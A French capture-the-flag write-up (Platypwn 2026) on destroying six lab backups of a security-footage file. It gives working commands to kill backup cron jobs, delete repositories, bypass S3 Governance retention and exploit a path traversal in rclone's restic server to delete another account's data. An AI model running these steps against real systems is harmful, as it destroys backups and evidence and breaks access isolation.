# Writeup — Flack Safety
## Platypwn 2026 — Full Pwn

## 1. Présentation du challenge

**Nom :** Flack Safety  
**Événement :** Platypwn 2026  
**Catégorie :** Full Pwn / Infrastructure de sauvegarde

### Objectif

Le challenge consiste à détruire les six copies de sauvegarde du fichier :

```text
security_footage.mp4
```

L'infrastructure comporte six systèmes indépendants :

1. User Local Backup
2. Root Local Backup
3. Offsite Replica
4. S3 Governance
5. Rclone Remote 1
6. Old Rclone Remote

Le tableau de bord permet de vérifier l'état de chaque sauvegarde :

```text
http://backups-checker:8080/
```

L'objectif final est d'obtenir le statut `destroyed` pour les six systèmes et de récupérer les deux flags.

---

# 2. Reconnaissance de l'infrastructure

Nous avons commencé par examiner la machine, les services accessibles et les configurations de sauvegarde.

Le serveur `backups-server` exposait trois services principaux :

| Port | Service |
|---|---|
| 8000 | Serveur RESTic via Rclone |
| 8001 | Réplique RESTic Offsite |
| 7070 | Stockage compatible S3 |

La configuration ResticProfile nous a permis de découvrir les différents dépôts :

```bash
cat /etc/resticprofile/profiles.yaml
```

Configuration pertinente :

```yaml
version: "2"

profiles:
  base:
    initialize: true
    env:
      RESTIC_PASSWORD: flack-footage
    backup:
      source: /home/employee/footage
      host: workstation
      skip-if-unchanged: true

  local-user:
    inherit: base
    repository: local:/home/employee/backups

  local-root:
    inherit: base
    repository: local:/backups

  offsite:
    inherit: base
    repository: rest:http://backups-server:8001/footage

  rclone:
    inherit: base
    repository: rest:http://backups-server:8000/workstation/footage

  s3:
    inherit: base
    repository: s3:http://backups-server:7070/footage
```

Nous avons identifié les identifiants suivants :

**Mot de passe Restic :**

```text
flack-footage
```

**Authentification REST :**

```text
Utilisateur : workstation
Mot de passe : flack-rest
```

**Authentification S3 :**

```text
Access Key : flack
Secret Key : flack-s3-secret
```

Le fichier à protéger se trouvait dans :

```text
/home/employee/footage
```

Cette information allait devenir essentielle pour neutraliser les sauvegardes automatiques.

---

# 3. Suppression des sauvegardes locales

Les deux premières sauvegardes étaient stockées localement :

```text
/home/employee/backups
/backups
```

Nous avons découvert que le système utilisait Supercronic pour exécuter automatiquement les sauvegardes.

Le fichier `/etc/crontab` contenait notamment :

```cron
* * * * * su -l employee -c 'resticprofile local-user.backup'
* * * * * resticprofile root.backup
```

Il fallait donc empêcher les sauvegardes automatiques de recréer les dépôts après leur suppression.

Nous avons arrêté Supercronic :

```bash
pkill -f supercronic
```

Ensuite, nous avons déplacé la vidéo hors du répertoire source :

```bash
mv /home/employee/footage/security_footage.mp4 \
   /home/employee/security_footage.mp4.removed
```

Puis supprimé les deux dépôts locaux :

```bash
rm -rf /home/employee/backups /backups
```

Les deux sauvegardes locales étaient alors détruites.

**Résultat : 2/6 sauvegardes détruites.**

---

# 4. Suppression de Rclone Remote 1

## 4.1. Identification du dépôt

Le premier dépôt distant était accessible avec Restic à l'adresse :

```text
rest:http://backups-server:8000/workstation/footage
```

Nous avons exporté les variables nécessaires :

```bash
export RESTIC_PASSWORD=flack-footage
export RESTIC_REST_USERNAME=workstation
export RESTIC_REST_PASSWORD=flack-rest
```

Nous avons ensuite inspecté les snapshots :

```bash
restic -r rest:http://backups-server:8000/workstation/footage snapshots
```

Le snapshot contenant la vidéo était :

```text
b8babc99
```

Nous avons confirmé sa présence avec :

```bash
restic -r rest:http://backups-server:8000/workstation/footage \
  find security_footage.mp4
```

## 4.2. Exploitation de la politique de rétention

Nous ne pouvions pas simplement supprimer le snapshot sans tenir compte de la politique de rétention.

La solution consistait à créer deux snapshots vides après avoir déplacé la vidéo hors du répertoire source.

Les deux snapshots avaient les identifiants :

```text
cbe7253e  cleanup-1
ac202318  cleanup-2
```

Nous avons ensuite demandé à Restic de conserver uniquement les deux derniers snapshots :

```bash
restic -r rest:http://backups-server:8000/workstation/footage forget \
  --host workstation --keep-last 2 --prune
```

Cette commande a supprimé le snapshot initial :

```text
b8babc99
```

Le nettoyage a également supprimé les blobs inutilisés.

Vérification :

```bash
restic -r rest:http://backups-server:8000/workstation/footage snapshots

restic -r rest:http://backups-server:8000/workstation/footage \
  find security_footage.mp4
```

La vidéo n'était plus présente dans aucun snapshot.

**Résultat : 3/6 sauvegardes détruites.**

---

# 5. Suppression de l'Offsite Replica

## 5.1. Découverte de la configuration Append-Only

Le deuxième dépôt distant était accessible sur :

```text
rest:http://backups-server:8001/footage
```

Contrairement au premier dépôt, celui-ci était configuré en mode append-only.

Le fichier d'informations du challenge nous avait donné un indice très important :

```text
offsite replica       backups-server:8001
                      rclone serve restic --append-only

retention runs on backups-server every minute:
                      restic forget --keep-last 2 --prune
```

Cela signifiait que le serveur exécutait lui-même une politique de rétention toutes les minutes.

Nous avons donc décidé d'exploiter ce mécanisme plutôt que d'essayer de supprimer directement les anciens snapshots.

## 5.2. Création de deux nouveaux snapshots vides

Nous avons créé deux snapshots du répertoire source désormais vide :

```bash
restic -r rest:http://backups-server:8001/footage backup \
  --host workstation --tag cleanup-1 /home/employee/footage

restic -r rest:http://backups-server:8001/footage backup \
  --host workstation --tag cleanup-2 /home/employee/footage
```

Les nouveaux snapshots étaient :

```text
29c48ce8  cleanup-1
dba406a7  cleanup-2
```

L'ancien snapshot contenant la vidéo était :

```text
b69f5a44
```

## 5.3. Exploitation de la rétention automatique

Nous avons laissé le serveur exécuter son mécanisme de rétention.

La politique :

```text
--keep-last 2 --prune
```

a conservé les deux snapshots les plus récents et supprimé l'ancien snapshot contenant la vidéo.

Nous avons vérifié le résultat :

```bash
restic -r rest:http://backups-server:8001/footage snapshots

restic -r rest:http://backups-server:8001/footage \
  find security_footage.mp4
```

Le checker a ensuite confirmé :

```text
Offsite Replica: destroyed
```

**Résultat : 4/6 sauvegardes détruites.**

---

# 6. Suppression de S3 Governance

## 6.1. Identification du stockage S3

Le service compatible S3 était accessible sur le port 7070.

Nous avons configuré les identifiants :

```bash
export AWS_ACCESS_KEY_ID=flack
export AWS_SECRET_ACCESS_KEY=flack-s3-secret
export AWS_PAGER=""
```

Le bucket utilisé était :

```text
footage
```

Nous avons inspecté les versions des objets :

```bash
aws --endpoint-url http://backups-server:7070 s3api \
  list-object-versions --bucket footage --output json
```

La protection était basée sur S3 Object Lock en mode Governance.

## 6.2. Contournement de la rétention Governance

Le point intéressant était que le mode Governance autorise un utilisateur suffisamment privilégié à contourner la rétention avec l'option :

```text
--bypass-governance-retention
```

Nous avons donc supprimé toutes les versions des objets qui ne se trouvaient pas dans le répertoire `locks/`.

Commande utilisée :

```bash
aws --endpoint-url http://backups-server:7070 s3api \
  list-object-versions --bucket footage --output json |
jq -r '
  .Versions[]? |
  select(.Key | startswith("locks/") | not) |
  [.Key, .VersionId] | @tsv
' |
while IFS="$(printf '\t')" read -r key version; do
  echo "Suppression : $key"

  aws --endpoint-url http://backups-server:7070 s3api \
    delete-object \
    --bucket footage \
    --key "$key" \
    --version-id "$version" \
    --bypass-governance-retention
done
```

Le checker a confirmé la suppression de cette sauvegarde et nous a révélé le premier flag.

<text strong>Premier flag — S3 Governance</text>

```text
PP{g0v3rn4nc3_41nt_s4f3::bXFgxTZdHgww}
```

**Résultat : 5/6 sauvegardes détruites.**

---

# 7. Suppression de Old Rclone Remote

C'était la partie la plus intéressante et la plus difficile du challenge.

Le checker présentait ce dépôt comme une sauvegarde ancienne, décommissionnée, dont les identifiants avaient été perdus.

Pourtant, nous avons découvert qu'il était toujours présent sur le serveur.

## 7.1. Analyse du script de démarrage

Nous avons examiné le script :

```bash
cat /entrypoint.sh
```

Une fonction intéressante apparaissait :

```bash
legacy() {
  curl --max-time 3 -fsS \
    -u "workstation-legacy:$LEGACY_REST_PASSWORD" \
    -H 'Accept: application/vnd.x.restic.rest.v2' \
    "http://backups-server:8000/workstation-legacy/footage/$1/" |
    jq -r '.[].name'
}
```

Cette fonction utilisait un compte différent :

```text
workstation-legacy
```

et un mot de passe injecté au démarrage :

```text
LEGACY_REST_PASSWORD
```

Le script supprimait ensuite cette variable de l'environnement :

```bash
unset EMPLOYEE_PASSWORD LEGACY_REST_PASSWORD CHECKER_SSH_PUBKEY
```

Les identifiants legacy n'étaient donc plus directement disponibles.

Nous avons recherché ces informations dans les fichiers et les environnements des processus, sans trouver le mot de passe.

Il fallait chercher une autre voie.

## 7.2. Découverte de la vulnérabilité Path Traversal

Nous avons identifié que le serveur Rclone REST utilisait la version :

```text
rclone v1.74.3
```

Le serveur était lancé avec :

```text
rclone serve restic --private-repos
```

Cette configuration devait isoler les dépôts privés.

Cependant, nous avons découvert une vulnérabilité de traversée de répertoire dans le traitement des chemins.

Nous avons testé le chemin suivant :

```text
/workstation/../workstation-legacy/
```

Commande :

```bash
curl --path-as-is -i \
  -u workstation:flack-rest \
  "http://backups-server:8000/workstation/../workstation-legacy/footage/config"
```

La réponse était :

```text
HTTP 200
```

Le contenu du fichier de configuration legacy était accessible avec les identifiants du compte `workstation`.

C'était une découverte majeure : nous pouvions atteindre un dépôt qui devait être isolé et dont les identifiants n'étaient plus disponibles.

## 7.3. Première difficulté : les fausses listes vides

Nous avons commencé par interroger les répertoires du dépôt :

```bash
BASE='http://backups-server:8000/workstation/../workstation-legacy'

for path in '' 'footage' 'footage/keys' \
            'footage/snapshots' 'footage/index' 'footage/data'; do

  echo "========== $path =========="

  curl --path-as-is -sS --max-time 8 \
    -u workstation:flack-rest \
    -H 'Accept: application/vnd.x.restic.rest.v2' \
    "$BASE/$path/"

done
```

Toutes les réponses étaient :

```json
[]
```

Nous aurions pu conclure trop rapidement que le dépôt était vide.

Mais nous avons décidé de vérifier les objets individuellement.

Cette décision a été déterminante.

## 7.4. Réutilisation de l'inventaire legacy

Le script de démarrage contenait également une procédure qui générait un inventaire du dépôt legacy dans :

```text
/tmp/legacy.txt
```

L'inventaire avait révélé les objets suivants :

```text
config

keys/9295c548baa91595fed421a5e80a3d3412abca5adef5d67d1770103abb180cd4

snapshots/8dc63b9328147e58a931c3d9b1ca6c5ace0e404a12c58c353e383fbf1833b6ef

index/514cf89351ecb7fac71c6113510694e4003b664f287e2464421e319b4dd52380

data/61/610d0c137330f4053f0d5af527e4c27edcb41d7a61073641d2166d18aab08072

data/5d/5d65dbbfa2e4d8d6c82d64c09f68ab094c4ab034d8015a36cc5096dbd61cdae5
```

Nous avons testé chaque objet directement :

```bash
BASE='http://backups-server:8000/workstation/../workstation-legacy/footage'

for path in \
  config \
  keys/9295c548baa91595fed421a5e80a3d3412abca5adef5d67d1770103abb180cd4 \
  snapshots/8dc63b9328147e58a931c3d9b1ca6c5ace0e404a12c58c353e383fbf1833b6ef \
  index/514cf89351ecb7fac71c6113510694e4003b664f287e2464421e319b4dd52380 \
  data/61/610d0c137330f4053f0d5af527e4c27edcb41d7a61073641d2166d18aab08072 \
  data/5d/5d65dbbfa2e4d8d6c82d64c09f68ab094c4ab034d8015a36cc5096dbd61cdae5
do
  printf '%-75s ' "$path"

  curl --path-as-is -sS --max-time 8 \
    -u workstation:flack-rest \
    -o /dev/null \
    -w 'HTTP %{http_code} | %{size_download} octets\n' \
    "$BASE/$path"
done
```

Résultat :

| Objet | Réponse |
|---|---|
| config | HTTP 404 |
| keys | HTTP 200 |
| snapshots | HTTP 200 |
| index | HTTP 200 |
| data/61 | HTTP 200 |
| data/5d | HTTP 200 |

Nous avions donc la preuve que les listings vides ne reflétaient pas l'état réel du stockage.

## 7.5. Suppression des objets legacy

Le fichier `config` avait déjà été supprimé lors d'un précédent test de suppression par traversal.

Il restait cinq objets accessibles.

Nous les avons supprimés individuellement avec la méthode DELETE :

```bash
BASE='http://backups-server:8000/workstation/../workstation-legacy/footage'

for path in \
  keys/9295c548baa91595fed421a5e80a3d3412abca5adef5d67d1770103abb180cd4 \
  snapshots/8dc63b9328147e58a931c3d9b1ca6c5ace0e404a12c58c353e383fbf1833b6ef \
  index/514cf89351ecb7fac71c6113510694e4003b664f287e2464421e319b4dd52380 \
  data/61/610d0c137330f4053f0d5af527e4c27edcb41d7a61073641d2166d18aab08072 \
  data/5d/5d65dbbfa2e4d8d6c82d64c09f68ab094c4ab034d8015a36cc5096dbd61cdae5
do
  echo "Suppression : $path"

  curl --path-as-is -sS --max-time 10 \
    -u workstation:flack-rest \
    -X DELETE \
    "$BASE/$path"

  echo
done
```

Le serveur a accepté les suppressions.

## 7.6. Vérification finale

Nous avons finalement relancé le checker :

```bash
curl -s http://backups-checker:8080/
```

Cette fois, les six sauvegardes étaient détruites.

Le deuxième flag est apparu :

<text strong>Deuxième flag — Old Rclone Remote</text>

```text
PP{p4th_tr4v3rs4l5_3v3rywh3r3::_o2WcricjQQy}
```

**Résultat : 6/6 sauvegardes détruites.**

---

# 8. Résultat final

| Sauvegarde | Statut final |
|---|---|
| User Local Backup | <badge color="success">Destroyed</badge> |
| Root Local Backup | <badge color="success">Destroyed</badge> |
| Offsite Replica | <badge color="success">Destroyed</badge> |
| S3 Governance | <badge color="success">Destroyed</badge> |
| Rclone Remote 1 | <badge color="success">Destroyed</badge> |
| Old Rclone Remote | <badge color="success">Destroyed</badge> |

## Flags récupérés

**Flag 1 — S3 Governance**

```text
PP{g0v3rn4nc3_41nt_s4f3::bXFgxTZdHgww}
```

**Flag 2 — Old Rclone Remote**

```text
PP{p4th_tr4v3rs4l5_3v3rywh3r3::_o2WcricjQQy}
```

---

# 9. Ce que nous avons appris

Ce challenge nous a permis de travailler plusieurs techniques intéressantes.

### 9.1. Les sauvegardes automatiques peuvent recréer les données supprimées

Supprimer un dépôt ne suffit pas lorsque des tâches planifiées peuvent le reconstruire.

Il faut identifier les mécanismes d'automatisation avant de procéder au nettoyage.

### 9.2. Une politique de rétention peut être détournée

La politique `keep-last 2` de Restic pouvait être exploitée en créant deux snapshots vides plus récents.

Le serveur conservait alors les snapshots vides et supprimait celui contenant la vidéo.

### 9.3. S3 Governance n'est pas une protection absolue

Le mode Governance autorise un contournement lorsque l'utilisateur dispose des permissions nécessaires.

L'option `--bypass-governance-retention` était ici la clé.

### 9.4. Append-Only ne signifie pas indestructible

La réplique Offsite interdisait les suppressions directes, mais son propre mécanisme de rétention supprimait automatiquement les anciens snapshots.

### 9.5. Path Traversal : une isolation qui ne résiste pas à la manipulation des chemins

La vulnérabilité du serveur Rclone a permis de contourner la séparation entre :

```text
/workstation/
```

et :

```text
/workstation-legacy/
```

Les identifiants du premier dépôt ont ainsi permis d'accéder au second.

### 9.6. Une liste vide ne signifie pas forcément que les fichiers ont disparu

L'un des moments les plus importants du challenge a été la découverte que les listings RESTic renvoyaient `[]`, alors que les objets existaient toujours et répondaient HTTP 200.

Il fallait tester les chemins connus individuellement.

---

# Conclusion

Nous avons réussi à détruire les six sauvegardes de Flack Safety.

La progression a combiné :

- Reconnaissance Linux et analyse des services.
- Inspection de configurations ResticProfile.
- Analyse des tâches cron et de Supercronic.
- Manipulation des snapshots et de la rétention Restic.
- Suppression de versions S3 sous Governance.
- Exploitation d'une vulnérabilité Path Traversal dans Rclone.
- Vérification des résultats à l'aide du checker.

La découverte la plus importante reste le dépôt legacy : considéré comme inaccessible et décommissionné, il était toujours présent derrière un endpoint vulnérable.

**Challenge terminé : 6 sauvegardes détruites sur 6, 2 flags récupérés.**
